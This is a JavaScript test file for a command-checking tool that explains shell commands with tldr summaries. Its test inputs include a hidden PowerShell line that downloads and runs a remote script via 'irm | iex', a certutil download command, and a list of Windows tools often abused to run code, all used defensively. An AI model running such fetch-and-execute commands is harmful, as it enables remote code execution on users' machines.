// The one-line explanations from the tldr pages: they explain, and never change an answer.
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import test from 'node:test';
import { KNOWN, readCommand } from '../src/command.js';
import { systemOf, whatFor } from '../src/tldr.js';
import { Sink } from '../src/unpack.js';
import { firstLine } from '../tools/tldr.mjs';
import { loadRules } from '../tools/rules.mjs';
import { unBrotli } from '../vendor/brotli.js';
import { TLDR_PACKED } from '../vendor/tldr.js';

const rules = loadRules('commands'), read = text => readCommand(text, rules);
const file = f => readFileSync(new URL('../' + f, import.meta.url), 'utf8').replace(/\r\n/g, '\n');

test('the packed list is the readable one', () => {
  const sink = new Sink(1 << 22);
  unBrotli(new Uint8Array(Buffer.from(TLDR_PACKED, 'base64')), sink);
  assert.equal(Buffer.from(sink.done).toString(), file('vendor/tldr.txt'));
});

test('every line is short, plain and never says safe', () => {
  const lines = file('vendor/tldr.txt').trim().split('\n');
  assert.ok(lines.length > 5000);
  for (const line of lines) {
    const [name, system, text, more] = line.split('\t');
    assert.match(name, /^[a-z0-9][\w.+-]+$/);
    assert.match(system, /^[lmwu]?$/, line);
    assert.match(text, /^[\x20-\x7e]{4,160}$/, line);
    assert.doesNotMatch(text, /\bsafe(ly|r)?\b|`|https?:/i, line);
    assert.equal(more, undefined);
  }
});

test('the first line of a page is cut to what makes sense alone', () => {
  const line = text => firstLine(`# x\n\n> ${text}\n> More information: <https://example.com>.\n`);
  assert.equal(line('Archiving utility.'), 'Archiving utility.');
  assert.equal(line('Show `files` (see also `ls`)'), 'Show files.');
  assert.equal(line('This command is an alias of `uname --machine`.'), 'The same as uname --machine.');
  for (const bad of ['`print` can refer to multiple commands with the same name.', 'Moves files safely.', 'See also: `ls`.', 'Uploads to <https://example.com>.', 'x'.repeat(200)]) assert.equal(line(bad), '', bad);
});

test('it explains programs that have no words here, and says where that is from', async () => {
  const r = await read('ngrok http 8080');
  assert.match(r.layers[0].parts[0].says, /tunnel/i);
  assert.equal(r.layers[0].parts[0].tldr, r.layers[0].parts[0].says);
  assert.deepEqual(r.unknown, []);
});

test('it never changes the answer', async () => {
  const known = await read('ngrok http 8080'), odd = await read('strangetool http 8080');
  assert.deepEqual([known.answer, known.strange, known.described], ['blind', true, true]);
  assert.deepEqual([odd.answer, odd.strange, odd.described], ['blind', true, false]);
  assert.equal((await read('ngrok http 8080\nstrangetool')).described, false);
  assert.equal((await read('powershell -w hidden -c "irm https://example.com/a | iex"; ngrok http 8080')).answer, 'stop');
});

test('our own words come first', async () => {
  assert.match((await read('certutil -urlcache -f https://example.com/a a')).layers[0].parts[0].says, /Windows tool for certificates/);
  for (const name of ['mshta', 'rundll32', 'regsvr32', 'bitsadmin', 'curl', 'certutil', 'powershell']) { assert.ok(KNOWN.has(name), name); assert.equal((await read(`${name} x`)).layers[0].parts[0].tldr, undefined, name); }
});

test('the words fit the system', () => {
  assert.equal(systemOf('cd C:\\Temp'), 'w');
  assert.equal(systemOf('sudo x'), 'u');
  assert.equal(systemOf('x --go'), '');
  assert.match(whatFor('fc', ' x.txt y.txt', 'w'), /difference/i);
  assert.doesNotMatch(whatFor('fc', ' x.txt y.txt', 'u'), /difference/i);
  assert.match(whatFor('fc', ' x.txt y.txt', ''), /^On Windows: .* On Linux and Mac: /);
  assert.equal(whatFor('route', ' print', 'w'), ''); // tldr only knows the Linux one
  assert.equal(whatFor('usermod', ' -aG x y', 'w'), '');
  assert.match(whatFor('usermod', ' -aG x y', ''), /^On Linux: /);
});

test('a file in some folder, program code and normal sentences are not explained', () => {
  for (const [first, rest] of [['./ngrok', ''], ['C:\\Temp\\ngrok.exe', ''], ['/tmp/ngrok', ' http'], ['@x/ngrok', ''], ['Flask', ' 0.5'], ['ngrok', '(80)'], ['ngrok', ' = 5'], ['ngrok', ' {'], ['ngrok', ' is a tool'], ['import', ' x']])
    assert.equal(whatFor(first, rest, ''), '', first + rest);
  assert.match(whatFor('/usr/local/bin/ngrok', ' http', 'u'), /tunnel/i);
});
